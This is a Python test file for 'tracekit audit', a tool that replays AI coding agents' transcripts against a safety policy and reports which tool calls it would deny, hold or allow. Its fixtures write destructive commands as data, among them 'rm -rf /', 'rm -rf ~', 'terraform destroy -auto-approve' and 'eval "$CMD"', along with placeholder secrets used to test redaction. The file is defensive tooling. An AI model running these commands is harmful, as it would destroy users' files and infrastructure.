"""Tests for `tracekit audit` (issue #490)."""
from __future__ import annotations

import contextlib
import io
import json
import os
import shutil
import sqlite3
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

from factories import TOO_DEEP_JSON
from tracekit import __version__, agent_hooks, audit, cli
from tracekit.integrations import harness_hooks
from tracekit.signer.service import DEFAULT_POLICY, evaluate, load_policy


def _call(tool, args, days_ago=0):
    """An assistant line with one tool use, as Claude Code writes it."""
    at = datetime.now(timezone.utc) - timedelta(days=days_ago)
    return {"type": "assistant", "timestamp": at.isoformat().replace("+00:00", "Z"),
            "message": {"content": [{"type": "tool_use", "name": tool, "input": args}]}}


def _rollout(item, days_ago=0):
    """Synthetic Codex rollout envelope checked against the documented format."""
    at = datetime.now(timezone.utc) - timedelta(days=days_ago)
    return {"type": "response_item", "timestamp": at.isoformat().replace("+00:00", "Z"), "payload": item}


def _cursor_call(tool, args):
    """An assistant line with one tool use, as Cursor writes it in an agent transcript: no id, no time (#716)."""
    return {"role": "assistant", "message": {"content": [{"type": "tool_use", "name": tool, "input": args}]}}


def _line(tool, args, days_ago=0, **extra):
    """A line of a calls file (#714)."""
    at = datetime.now(timezone.utc) - timedelta(days=days_ago)
    return {"time": at.isoformat().replace("+00:00", "Z"), "tool": tool, "args": args, **extra}


def _gemini_msg(mid, calls, days_ago=0):
    """A Gemini CLI message line with tool calls (#715): calls are (id, name, args)."""
    at = (datetime.now(timezone.utc) - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")
    return {"id": mid, "timestamp": at, "type": "gemini", "content": "", "toolCalls": [
        {"id": cid, "name": name, "args": args, "status": "success", "timestamp": at} for cid, name, args in calls]}


def _write_jsonl(path: Path, lines: list[dict | str]):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8", newline="\n") as f:
        for line in lines:
            f.write((line if isinstance(line, str) else json.dumps(line)) + "\n")


def _ms(days_ago=0):
    """A Cline message's ts: milliseconds since the epoch."""
    return int((datetime.now(timezone.utc) - timedelta(days=days_ago)).timestamp() * 1000)


def _cline_use(name, args, ts=None):
    """A Cline assistant message with one tool_use block (ts in ms, if given)."""
    msg = {"role": "assistant", "content": [{"type": "text", "text": "ok"},
                                            {"type": "tool_use", "id": "toolu_1", "name": name, "input": args}]}
    return {**msg, "ts": ts} if ts is not None else msg


def _write_json(path: Path, doc):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(doc if isinstance(doc, str) else json.dumps(doc), encoding="utf-8")


QWEN_RECORDED = Path(__file__).parent / "data" / "audit" / "qwen-code-0.27.4"
OPENCODE_RECORDED = Path(__file__).parent / "data" / "audit" / "opencode-1.19.5" / "rows.json"
COPILOT_SESSIONS = Path(__file__).parent / "data" / "audit" / "copilot-cli"


def _qwen_rec(kind, days_ago=0, session="q1", **extra):
    """A Qwen Code session record (#869): kind is user, assistant, tool_result or system."""
    at = (datetime.now(timezone.utc) - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")
    return {"uuid": f"u-{kind}", "parentUuid": None, "sessionId": session, "timestamp": at, "type": kind,
            "cwd": "/w", "version": "0.27.4", **extra}


def _qwen_call(cid, name, args, days_ago=0, session="q1"):
    """An assistant record with one functionCall part, as Qwen Code 0.27.4 writes it."""
    return _qwen_rec("assistant", days_ago, session, message={"role": "model", "parts": [
        {"functionCall": {"id": cid, "name": name, "args": args}}]})


def _qwen_logged(cid, name, args, days_ago=0, session="q1"):
    """A ui_telemetry record of a tool call, as Qwen Code 0.27.4 writes one for each call it runs."""
    return _qwen_rec("system", days_ago, session, subtype="ui_telemetry", systemPayload={"uiEvent": {
        "event.name": "qwen-code.tool_call", "call_id": cid, "function_name": name, "function_args": args,
        "status": "success"}})


def _copilot_call(cid, name, args, days_ago=0, **extra):
    """A Copilot CLI tool.execution_start event, the line its events.jsonl holds for each tool call (#1331)."""
    at = (datetime.now(timezone.utc) - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")
    return {"type": "tool.execution_start", "data": {"toolCallId": cid, "toolName": name, "arguments": args},
            "id": f"e-{cid}", "timestamp": at, "parentId": None, **extra}


def _home(home: Path) -> dict:
    """The environment that puts a test's home (and Windows' APPDATA) at home: no agent's real folder is read."""
    return {"HOME": str(home), "USERPROFILE": str(home), "APPDATA": str(home / "AppData")}


def _run(*argv):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = cli.main(["audit", *argv])
    return code, out.getvalue(), err.getvalue()


class TestAudit(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        # a home of the test's own: the person's Claude Code settings (Tracekit's hooks installed there change audit's
        # last line, #902) are not the test's
        env = mock.patch.dict(os.environ, {"HOME": str(self.root / "home"), "USERPROFILE": str(self.root / "home")})
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("CLAUDE_CONFIG_DIR", None)
        os.environ.pop("COPILOT_HOME", None)

    def tearDown(self):
        self.tmp.cleanup()

    def test_held_denied_allowed_and_malformed(self):
        _write_jsonl(self.root / "proj" / "session-abc.jsonl", [
            _call("Bash", {"command": "rm -rf /"}), _call("Bash", {"command": "terraform destroy -auto-approve"}),
            _call("Bash", {"command": "ls -la"}), "this is not json", {"type": "user", "message": {"content": "hi"}}])
        report = audit.audit(str(self.root))
        self.assertEqual(report["counts"], {"deny": 1, "ask": 1, "flag": 0, "allow": 1})
        self.assertIn("TK-D004", report["by_rule"])
        self.assertIn("TK-A001", report["by_rule"])
        self.assertEqual(report["skipped_malformed"], 1)
        self.assertEqual({c["session"] for c in report["calls"]}, {"session-abc"})
        self.assertTrue(all(c["time"] for c in report["calls"]))
        self.assertNotIn("text", report["calls"][0])   # the command text only with --show
        self.assertIn("not a signed record", report["disclaimer"])

    def test_held_calls_a_day_and_where_the_answers_are(self):
        _write_jsonl(self.root / "proj" / "s.jsonl", [
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=2),
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=1),
            _call("Bash", {"command": "ls -la"})])
        report = audit.audit(str(self.root), since="4d")
        self.assertEqual(report["holds_a_day"], 1)   # two holds in the two days from the first call, not in the four asked
        _, out, _ = _run(str(self.root), "--since", "4d")
        self.assertIn("  held calls: 1 a day. Who answered them, and how fast, is in the signed approval records: "
                      "tracekit report\n", out)
        _write_jsonl(self.root / "proj" / "s.jsonl", [_call("Bash", {"command": "ls -la"})])
        self.assertNotIn("held calls:", _run(str(self.root))[1])   # none held

    def test_the_span_starts_at_the_first_call_in_the_window(self):
        _write_jsonl(self.root / "proj" / "s.jsonl", [
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=0.1),
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=0.1)])
        self.assertLess(audit.audit(str(self.root), since="30d")["span_s"], 86400)   # not 30 days

    def test_under_a_day_the_count_is_over_the_window_not_a_daily_rate(self):
        _write_jsonl(self.root / "proj" / "s.jsonl", [
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=0.1),
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=0.1)])
        report = audit.audit(str(self.root), since="3h")
        self.assertIsNone(report["holds_a_day"])
        _, out, _ = _run(str(self.root), "--since", "3h")
        self.assertRegex(out, r"  held calls: 2 in 2h 2\dm\. Who answered")

    def test_a_subagents_calls_count_under_its_session(self):
        _write_jsonl(self.root / "proj" / "s1.jsonl", [_call("Bash", {"command": "ls"})])
        _write_jsonl(self.root / "proj" / "s1" / "subagents" / "agent-a.jsonl", [_call("Bash", {"command": "ls"})])
        report = audit.audit(str(self.root))
        self.assertEqual((report["sessions"], {c["session"] for c in report["calls"]}), (1, {"s1"}))

    def test_a_workflow_agents_calls_count_under_its_session(self):
        """1.5.3 review: a workflow's agents (<session>/subagents/workflows/<wf>/agent-*.jsonl) were each counted as a
        session of their own, 223 of 641 on a real folder."""
        _write_jsonl(self.root / "proj" / "s1.jsonl", [_call("Bash", {"command": "ls"})])
        _write_jsonl(self.root / "proj" / "s1" / "subagents" / "workflows" / "wf_1" / "agent-b.jsonl",
                     [_call("Bash", {"command": "ls"})])
        report = audit.audit(str(self.root))
        self.assertEqual((report["sessions"], {c["session"] for c in report["calls"]}), (1, {"s1"}))

    def test_a_call_copied_into_another_file_counts_once(self):
        """1.5.3 review: a resumed or forked session's file repeats the tool uses it copied, and a subagent's file some
        of its sidechain's: 2,529 of 158,283 calls on a real folder were counted twice, a deny read as two."""
        deny = _call("Bash", {"command": "rm -rf /"})
        deny["message"]["content"][0]["id"] = "toolu_1"
        odd = _call("Bash", {"command": "rm -rf /"})
        odd["message"]["content"][0]["id"] = {"not": "a string"}   # counted, as a call with no id is
        _write_jsonl(self.root / "proj" / "s1.jsonl", [deny, odd])
        _write_jsonl(self.root / "proj" / "s2.jsonl", [deny])
        self.assertEqual(audit.audit(str(self.root))["counts"]["deny"], 2)
        other = _call("Bash", {"command": "rm -rf ~"})   # another call under a reused id (a proxy's, a backend's)
        other["message"]["content"][0]["id"] = "toolu_1"
        _write_jsonl(self.root / "proj" / "s3.jsonl", [other])
        self.assertEqual(audit.audit(str(self.root))["counts"]["deny"], 3)

    def test_a_root_inside_a_folder_named_subagents_keeps_its_sessions_apart(self):
        """Review of #541: the session came from the whole path, so a folder named subagents above the root put every
        transcript in one session."""
        root = self.root / "subagents" / "projects"
        for s in ("s1", "s2"):
            _write_jsonl(root / "proj" / f"{s}.jsonl", [_call("Bash", {"command": "ls"})])
        report = audit.audit(str(root))
        self.assertEqual((report["sessions"], {c["session"] for c in report["calls"]}), (2, {"s1", "s2"}))

    def test_a_since_out_of_range_or_not_in_the_past_exits_2(self):
        """1.5.3 review: a --since of 400 digits of days ended in an OverflowError traceback."""
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"})])
        for since, said in (("9" * 400 + "d", "is out of range"), ("3000000d", "is out of range"),
                            ("2999-01-01", "is not in the past"), ("0d", "is not in the past")):
            with self.subTest(since=since[:12]):
                code, _, err = _run(str(self.root), "--since", since)
                self.assertEqual(code, 2, err)
                self.assertIn(said, err)

    def test_a_call_the_engine_fails_on_is_a_deny_as_the_signer_decides_it(self):
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"})])
        with mock.patch("tracekit.policy2.engine.Engine.decide", side_effect=RuntimeError("boom")):
            report = audit.audit(str(self.root))
        self.assertEqual(report["counts"]["deny"], 1)
        self.assertEqual(report["by_rule"], {"TK-ENGINE-ERROR": 1})
        self.assertEqual(report["skipped_malformed"], 0)

    def test_each_call_is_decided_as_the_signer_decides_it(self):
        """The 1.6.0 review: audit decided a call on its name alone, so mcp__<server>__<tool> missed the rules on
        mcp:<server>/<tool> and on the tool's bare name, and Claude Code's PowerShell tool missed the shell rules."""
        _write_jsonl(self.root / "s.jsonl", [_call("mcp__acme__tracekit_demo_ask", {"x": 1}),
                                             _call("PowerShell", {"command": "rm -rf /"})])
        report = audit.audit(str(self.root))
        self.assertEqual([c["verdict"] for c in report["calls"]], ["ask", "deny"])
        self.assertEqual(report["counts"], {"deny": 1, "ask": 1, "flag": 0, "allow": 0})

    def test_a_line_nested_past_what_json_takes_is_malformed_and_the_rest_is_read(self):
        """Review of 1.5.3: its RecursionError made the whole file unreadable, its calls uncounted."""
        _write_jsonl(self.root / "s.jsonl", [TOO_DEEP_JSON, _call("Bash", {"command": "ls"})])
        report = audit.audit(str(self.root))
        self.assertEqual((report["counts"]["allow"], report["skipped_malformed"], report["unreadable"]), (1, 1, []))

    def test_an_unreadable_file_is_counted_and_skipped(self):
        bad = self.root / "proj" / "bad.jsonl"
        _write_jsonl(bad, [_call("Bash", {"command": "rm -rf /"})])
        bad.chmod(0)
        if os.access(bad, os.R_OK):   # root, or a file system that ignores the mode (Windows)
            self.skipTest("the file stays readable here")
        report = audit.audit(str(self.root))
        self.assertEqual(len(report["unreadable"]), 1)
        self.assertEqual(report["calls"], [])

    def test_no_symlink_is_followed_but_a_root_reached_through_one_is_read(self):
        with tempfile.TemporaryDirectory() as outside:
            real = Path(outside) / "other.jsonl"
            _write_jsonl(real, [_call("Bash", {"command": "rm -rf /"})])
            try:
                (self.root / "link.jsonl").symlink_to(real)
                (self.root / "linkdir").symlink_to(outside, target_is_directory=True)
            except OSError:   # Windows without the privilege
                self.skipTest("no symlinks here")
            self.assertEqual(audit.audit(str(self.root))["calls"], [])
            self.assertEqual(audit.audit(str(self.root / "linkdir"))["counts"]["deny"], 1)   # a root that is a symlink

    def test_since_keeps_only_newer_calls(self):
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "echo old"}, days_ago=30),
                                             _call("Bash", {"command": "echo new"}, days_ago=1)])
        ten_days_ago = datetime.now(timezone.utc) - timedelta(days=10)
        for since in ("10d", "240h", ten_days_ago.astimezone(timezone(timedelta(hours=5))).isoformat(),
                      ten_days_ago.replace(tzinfo=None).isoformat()):   # an offset, and none (UTC)
            report = audit.audit(str(self.root), since=since, show=True)
            self.assertEqual([c["text"] for c in report["calls"]], ["Bash echo new"], since)
        self.assertEqual(audit.audit(str(self.root), since="30m")["calls"], [])
        with self.assertRaises(ValueError):
            audit.audit(str(self.root), since="last week")

    def test_a_last_line_without_a_newline_is_read(self):
        """A finished transcript's last line may lack its newline: audit dropped it, 0 calls and 0 malformed."""
        path = self.root / "s.jsonl"
        path.write_text(json.dumps(_call("Bash", {"command": "rm -rf /"})), encoding="utf-8")
        self.assertEqual(audit.audit(str(self.root))["counts"]["deny"], 1)
        path.write_text(json.dumps(_call("Bash", {"command": "ls"})) + '\n{"type": "assis', encoding="utf-8")
        report = audit.audit(str(self.root))   # a line still being written is counted, not dropped
        self.assertEqual((report["counts"]["allow"], report["skipped_malformed"]), (1, 1))

    def test_show_redacts_secrets_as_the_signer_does(self):
        key = "sk-ant-" + "a1B2c3D4e5F6g7H8i9J0" * 2
        _write_jsonl(self.root / "s.jsonl", [
            _call("Bash", {"command": f"export ANTHROPIC_API_KEY={key}"}),
            _call("Bash", {"command": "cat > .env <<'EOF'\nSTRIPE_WEBHOOK=whsec_abc123\nEOF"})])
        key_text, env_text = (c["text"] for c in audit.audit(str(self.root), show=True)["calls"])
        self.assertNotIn(key, key_text)
        self.assertIn("export ANTHROPIC_API_KEY=", key_text)
        self.assertNotIn("whsec_abc123", env_text)   # a .env write: every value, as the signer redacts it
        self.assertIn("STRIPE_WEBHOOK=", env_text)

    def test_the_command_prints_the_report_and_json_matches_it(self):
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "rm -rf /"}), _call("Bash", {"command": "ls"})])
        report = audit.audit(str(self.root))
        code, out, err = _run(str(self.root), "--json")
        self.assertEqual(code, 0)
        self.assertEqual(json.loads(out)["counts"], report["counts"])
        self.assertIn("tracekit audit is experimental", err)
        text = audit.format_report(report)
        self.assertTrue(text.startswith("a replay against today's policy, not a signed record\n"))
        self.assertIn("2 tool calls in 1 session: Tracekit would have denied 1 and held 0 for a person; it would have "
                      "flagged 0 and allowed 1.\n", text)
        self.assertIn("  TK-D004: 1  (recursive delete of root or home)\n", text)   # what each rule is
        self.assertIn("  deny: 1\n", text)
        self.assertIn("Bash  deny", text)
        self.assertNotIn("Bash  allow", text)   # the calls it would have stopped; --all lists every call
        self.assertIn("Bash  allow", audit.format_report(report, every=True))
        self.assertIn("Bash  allow", _run(str(self.root), "--all")[1])
        self.assertEqual(_run(str(self.root), "--since", "soon")[0], 2)
        code, _, err = _run(str(self.root / "missing"))
        self.assertEqual(code, 2)
        self.assertIn("no such folder", err)

    @mock.patch("shutil.which", lambda _: "/usr/local/bin/tracekit")   # installed: init is on PATH
    def test_the_text_ends_with_the_weeks_summary(self):
        """The report's last lines say the week in one read: calls, held and blocked, the rules that stopped them most
        (a flag is no stop) and how to have Tracekit decide these calls as they run."""
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "rm -rf /"}),
                                             _call("Bash", {"command": "terraform destroy -auto-approve"}),
                                             _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=1),
                                             _call("Bash", {"command": "ls"})])
        _, out, _ = _run(str(self.root), "--since", "7d")
        self.assertTrue(out.endswith(
            "\n\nyour agent's week: 4 tool calls; Tracekit would have held 2 and blocked 1\n"
            "  top: TK-A001 destroying a deployment, database or volume (2), TK-D004 recursive delete of root or home (1)\n"
            "  to have Tracekit decide these calls as they run: tracekit init --dev --v2\n"), out)
        self.assertIn("\nyour agent's 2 days: 4 tool calls;", _run(str(self.root), "--since", "2d")[1])
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"})])
        self.assertTrue(_run(str(self.root))[1].endswith(
            "\nyour agent's transcripts: 1 tool call; Tracekit would have held 0 and blocked 0\n"
            "  to have Tracekit decide these calls as they run: tracekit init --dev --v2\n"))
        self.assertNotIn("your agent's", _run(str(self.root), "--json")[1] + _run(str(self.root), "--share")[1])

    def test_without_tracekit_on_path_the_guard_line_says_to_install_it(self):
        """`uvx --from tracekit-ai tracekit audit` runs with no tracekit on PATH: init alone would not be found."""
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"})])
        with mock.patch("shutil.which", return_value=None):
            out = _run(str(self.root))[1]
        self.assertTrue(out.endswith(
            "\n  to have Tracekit decide these calls as they run: pip install tracekit-ai, then tracekit init --dev "
            "--v2\n"))

    def test_with_the_hooks_installed_the_last_line_says_they_decide_live(self):
        """audit's last line suggests init only when Tracekit's hooks aren't there; with them installed for a Claude
        Code audit it says new calls are decided as they run (#888)."""
        from tracekit import install
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"})])
        with mock.patch.object(install, "user_settings_all", return_value=["settings.json"]), \
                mock.patch.object(install, "_v2_hooks_in", return_value=True):
            out = _run(str(self.root))[1]
        self.assertTrue(out.endswith(
            "\n  Tracekit's hooks are installed, so new calls are decided as they run\n"), out)
        self.assertNotIn("to have Tracekit decide these calls as they run", out)

    @mock.patch("shutil.which", lambda _: "/usr/local/bin/tracekit")
    def test_the_guard_line_names_the_calls_files_agent(self):
        """The 1.7.0 review: audit --agent codex ended with init without --agent, which installs Claude Code's hooks."""
        _write_jsonl(self.root / "calls.jsonl", [_line("Bash", {"command": "ls"})])
        for agent in (*agent_hooks.AGENT_NAMES, "claude", None):
            with self.subTest(agent=agent):
                code, out, err = _run("--calls", str(self.root / "calls.jsonl"), *(["--agent", agent] if agent else []))
                self.assertEqual(code, 0, err)
                flag = f" --agent {agent}" if agent in agent_hooks.AGENT_NAMES else ""   # claude is init's default
                self.assertTrue(out.endswith(
                    f"\n  to have Tracekit decide these calls as they run: tracekit init --dev --v2{flag}\n"), out)
        with mock.patch("shutil.which", return_value=None):
            out = _run("--calls", str(self.root / "calls.jsonl"), "--agent", "codex")[1]
        self.assertTrue(out.endswith(", then tracekit init --dev --v2 --agent codex\n"), out)

    def test_the_default_folder_is_in_claude_config_dir_when_it_is_set(self):
        _write_jsonl(self.root / "config" / "projects" / "p" / "s.jsonl", [_call("Bash", {"command": "rm -rf /"})])
        home = self.root / "home"   # no .claude: a fallback to ~/.claude/projects finds nothing
        home.mkdir()
        with mock.patch.dict(os.environ, {"HOME": str(home), "USERPROFILE": str(home)}):
            self.assertEqual(_run("--json")[0], 2)
            os.environ["CLAUDE_CONFIG_DIR"] = str(self.root / "config")
            code, out, _ = _run("--json")
        self.assertEqual(code, 0)
        self.assertEqual(json.loads(out)["counts"]["deny"], 1)

    def test_share_is_counts_only(self):
        """#521: --share, a field report a person posts where anyone reads it, holds the counts and the window's length,
        never a session, path, time, call or what was said, though the transcripts and the report hold them. A rule that
        only also matched its call is marked so, and an engine check as not placed: a flag rule read as why a call was
        denied. A rule id a policy's author chose is counted as "custom rule": it was printed as it was."""
        mark = "LEAKMARK"
        said = _call("Bash", {"command": f"rm -rf ~/{mark}-home"})
        said["message"]["content"].insert(0, {"type": "text", "text": f"{mark}-said: I'll clear it"})
        sub = _call("Read", {"file_path": f"/home/{mark}-user/notes.txt"})
        _write_jsonl(self.root / f"{mark}-project" / f"{mark}-session.jsonl", [
            {"type": "user", "message": {"content": f"{mark}-prompt: tidy /srv/{mark}-repo"}}, said,
            _call("Bash", {"command": "rm -rf /"}),
            _call("Bash", {"command": f"terraform destroy -auto-approve -var host={mark}-host"}),
            _call("Bash", {"command": f"echo '{mark}-unterminated"}),
            _call("Bash", {"command": "ls"}, days_ago=30)])
        _write_jsonl(self.root / f"{mark}-project" / f"{mark}-session" / "subagents" / f"agent-{mark}.jsonl",
                     [{**sub, "agentId": f"{mark}-agent", "slug": f"{mark}-agent-name"}])
        report = audit.audit(str(self.root), since="7d", show=True)
        self.assertIn(mark, json.dumps(report))
        page = audit.share(report)
        self.assertEqual(page.splitlines(), [
            f"Tracekit {__version__} field report (tracekit audit --share): 7 days",
            "a replay against today's policy, not a signed record: 1 Claude Code session",
            "Tool calls: 5   allow 1, flag 1, ask 2, deny 1",
            "Calls by decision and day (24 hours each, day 1 from the window's start):",
            *[f"  Day {d}: allow 0, flag 0, ask 0, deny 0" for d in range(1, 7)],
            "  Day 7: allow 1, flag 1, ask 2, deny 1",
            "Calls by decision and rule (one call can match several rules):",
            "  deny TK-D004 1", "  deny TK-F003 1 (also matched, not why)", "  ask TK-A001 1",
            "  ask TK-SHELL-PARSE 1 (not placed)", "  flag TK-F003 1",
            "  ask TK-SHELL-PARSE quote 1"])
        self.assertEqual(audit.share(audit.audit(str(self.root))).splitlines()[0],
                         f"Tracekit {__version__} field report (tracekit audit --share): every transcript")
        code, out, _ = _run(str(self.root), "--since", "7d", "--share")
        self.assertEqual((code, out), (0, page))
        policy = self.root / "policy.yaml"   # outside the transcripts: a .yaml file the audit doesn't read
        policy.write_text(f"description: our own\ndeny:\n  - {{id: {mark}-rule.acme-prod-db.internal, tool: Bash, "
                          f"pattern: {mark}-host, reason: a host of ours}}\n", encoding="utf-8")
        custom = audit.share(audit.audit(str(self.root), str(policy), since="7d"))
        self.assertIn("\n  deny custom rule 1\n", custom)
        for text in (page, custom):
            self.assertNotIn(mark, text)
            self.assertNotIn(self.tmp.name, text)
            self.assertNotRegex(text, r"\d{4}-\d\d-\d\d|\d\d:\d\d")   # no date or time
            self.assertNotRegex(text, r"(?i)\b(?:mon|tue|wed|thu|fri|sat|sun)")   # no weekday
            self.assertNotIn(str(int(report["window"][0])), text)   # nor the window's start

    def test_share_counts_each_day_of_the_window(self):
        """#746: with --since, --share gives the calls by decision for each 24 hours from the window's start, a day
        with none too, and the calls with no time on a line of their own."""
        def day(n, allow=0, ask=0, deny=0):
            return f"  Day {n}: allow {allow}, flag 0, ask {ask}, deny {deny}"
        _write_jsonl(self.root / "s.jsonl", [
            _call("Bash", {"command": "rm -rf /"}, days_ago=5.5), _call("Bash", {"command": "ls"}, days_ago=5.5),
            _call("Bash", {"command": "terraform destroy -auto-approve"}, days_ago=2.5),
            _call("Bash", {"command": "ls"}, days_ago=0.5), _call("Bash", {"command": "ls"}, days_ago=10),
            _call("Bash", {"command": "ls"}, days_ago=-1)])   # a clock ahead: the last day
        page = audit.share(audit.audit(str(self.root), since="7d"))
        self.assertEqual([line for line in page.splitlines() if "Day " in line],
                         [day(1), day(2, allow=1, deny=1), day(3), day(4), day(5, ask=1), day(6), day(7, allow=2)])
        self.assertNotIn("No time", page)
        _write_jsonl(self.root / "calls.jsonl", [_line("Bash", {"command": "rm -rf /"}, days_ago=1.5),
                                                 {"tool": "Bash", "args": {"command": "ls"}}])
        page = audit.share(audit.audit(calls=str(self.root / "calls.jsonl"), since="3d")).splitlines()
        self.assertEqual(page[3:8], ["Calls by decision and day (24 hours each, day 1 from the window's start):",
                                     day(1), day(2, deny=1), day(3), "  No time: allow 1, flag 0, ask 0, deny 0"])

    def test_a_call_before_the_window_is_on_no_day(self):
        """A call timed before --since's window is counted on no day, never wrapped to the last one."""
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"}, days_ago=0.5)])
        report = audit.audit(str(self.root), since="2d")
        report["calls"].append({**report["calls"][0], "verdict": "deny",
                                "time": datetime.fromtimestamp(report["window"][0] - 3600, timezone.utc).isoformat()})
        self.assertEqual([line for line in audit._by_day(report) if "Day " in line],
                         ["  Day 1: allow 0, flag 0, ask 0, deny 0", "  Day 2: allow 1, flag 0, ask 0, deny 0"])

    def test_share_folds_into_weeks_over_28_days(self):
        """#1123: over 28 days, --share folds day lines into 7-day weeks from the window's start (last week may be
        shorter), clamping clock-ahead calls and dropping pre-window ones."""
        def week(n, allow=0, ask=0, deny=0):
            return f"  Week {n}: allow {allow}, flag 0, ask {ask}, deny {deny}"
        _write_jsonl(self.root / "s.jsonl", [
            _call("Bash", {"command": "rm -rf /"}, days_ago=52.5),   # day 8 from window start -> Week 2
            _call("Bash", {"command": "ls"}, days_ago=52.5),
            _call("Bash", {"command": "ls"}, days_ago=0.5),   # in the 4-day 9th week -> Week 9
            _call("Bash", {"command": "ls"}, days_ago=65),   # before the window -> no week
            _call("Bash", {"command": "ls"}, days_ago=-1)])   # a clock ahead -> clamps to Week 9
        report = audit.audit(str(self.root), since="60d")
        lines = audit.share(report).splitlines()
        self.assertIn("Calls by decision and week (7 days each, week 1 from the window's start):", lines)
        self.assertEqual([line for line in lines if "Day " in line], [])
        self.assertEqual([line for line in lines if "Week " in line], [
            week(1), week(2, allow=1, deny=1), week(3), week(4), week(5), week(6), week(7), week(8), week(9, allow=2)])
        before = datetime.fromtimestamp(report["window"][0] - 3600, timezone.utc).isoformat()
        ahead = datetime.fromtimestamp(report["window"][1] + 5 * 86400, timezone.utc).isoformat()
        report["calls"].extend([{**report["calls"][0], "verdict": "deny", "time": before},
                                {**report["calls"][0], "verdict": "ask", "time": ahead}])
        self.assertEqual([line for line in audit._by_day(report) if "Week " in line], [
            week(1), week(2, allow=1, deny=1), week(3), week(4), week(5), week(6), week(7), week(8),
            week(9, allow=2, ask=1)])

    def test_share_weekly_no_time_follows_last_week(self):
        """#1123: in a weekly --share window, calls with no time print immediately after the last Week line."""
        def week(n, deny=0):
            return f"  Week {n}: allow 0, flag 0, ask 0, deny {deny}"
        _write_jsonl(self.root / "calls.jsonl", [_line("Bash", {"command": "rm -rf /"}, days_ago=50),
                                                 {"tool": "Bash", "args": {"command": "ls"}}])
        page = audit.share(audit.audit(calls=str(self.root / "calls.jsonl"), since="60d")).splitlines()
        self.assertEqual(page[3:14], [
            "Calls by decision and week (7 days each, week 1 from the window's start):",
            week(1), week(2, deny=1), week(3), week(4), week(5), week(6), week(7), week(8), week(9),
            "  No time: allow 1, flag 0, ask 0, deny 0"])

    def test_share_at_28_days_keeps_daily_lines(self):
        """#1123: 28 days is still daily, never folded into weeks."""
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"}, days_ago=0.5)])
        lines = audit.share(audit.audit(str(self.root), since="28d")).splitlines()
        self.assertIn("Calls by decision and day (24 hours each, day 1 from the window's start):", lines)
        self.assertEqual([line for line in lines if "Week " in line], [])
        self.assertEqual([line for line in lines if "Day " in line], [
            *[f"  Day {d}: allow 0, flag 0, ask 0, deny 0" for d in range(1, 28)],
            "  Day 28: allow 1, flag 0, ask 0, deny 0"])

    def test_share_has_no_day_lines_without_since(self):
        """Without --since a window starts at the first call: day lines would show how far back the transcripts go."""
        _write_jsonl(self.root / "s.jsonl", [_call("Bash", {"command": "ls"}, days_ago=3),
                                             _call("Bash", {"command": "ls"})])
        _write_jsonl(self.root / "calls.jsonl", [{"tool": "Bash", "args": {"command": "ls"}}])
        for report in (audit.audit(str(self.root)), audit.audit(calls=str(self.root / "calls.jsonl"))):
            page = audit.share(report)
            self.assertNotIn("Day ", page)
            self.assertNotIn("No time", page)
            self.assertIsNone(report["window"])

    def test_a_time_utc_cannot_hold_is_a_call_without_a_time(self):
        line = _call("Bash", {"command": "ls"})
        _write_jsonl(self.root / "s.jsonl", [{**line, "timestamp": "0001-01-01T00:00:00+05:00"}])
        self.assertEqual([c["time"] for c in audit.audit(str(self.root))["calls"]], [None])

    def test_control_characters_from_a_transcript_are_printed_as_text(self):
        _write_jsonl(self.root / "s.jsonl", [_call("Bash\x1b[2K", {"command": "ls"})])
        text = audit.format_report(audit.audit(str(self.root)), every=True)
        self.assertNotIn("\x1b", text)
        self.assertIn("\\u001b", text)

    def test_shell_parse_holds_say_their_cause(self):
        """#745: a TK-SHELL-PARSE hold keeps the engine's cause: on the call's record (so --json has it), counted
        by cause under the by-rule line of the text report with the cause's reason, and counted by cause name in
        --share, where the name alone leaves the machine."""
        path = self.root / "calls.jsonl"
        _write_jsonl(path, [_line("Bash", {"command": "echo 'open"}),
                            _line("Bash", {"command": "bash < script.sh"}),
                            _line("Bash", {"command": 'eval "$CMD"'})])
        report = audit.audit(calls=str(path))
        self.assertEqual([c.get("unread") for c in report["calls"]], ["quote", "input", "other"])
        self.assertEqual(report["unread_causes"], {"quote": 1, "input": 1, "other": 1})
        code, out, _ = _run("--calls", str(path), "--json")
        self.assertEqual(code, 0)
        self.assertEqual([c.get("unread") for c in json.loads(out)["calls"]], ["quote", "input", "other"])
        text = audit.format_report(report)
        self.assertIn("    quote: 1  (a quote on the line is never closed)", text)
        self.assertIn("    input: 1  (a shell or interpreter runs code from a pipe, a file or its input)", text)
        # a cause with no entry of its own in the engine's table gives TK-SHELL-PARSE's own reason
        self.assertIn("    other: 1  (the policy can't read what this shell command runs)", text)
        page = audit.share(report)
        self.assertIn("  ask TK-SHELL-PARSE quote 1", page)
        self.assertIn("  ask TK-SHELL-PARSE input 1", page)
        self.assertIn("  ask TK-SHELL-PARSE other 1", page)

    def test_share_prints_an_unknown_cause_as_other(self):
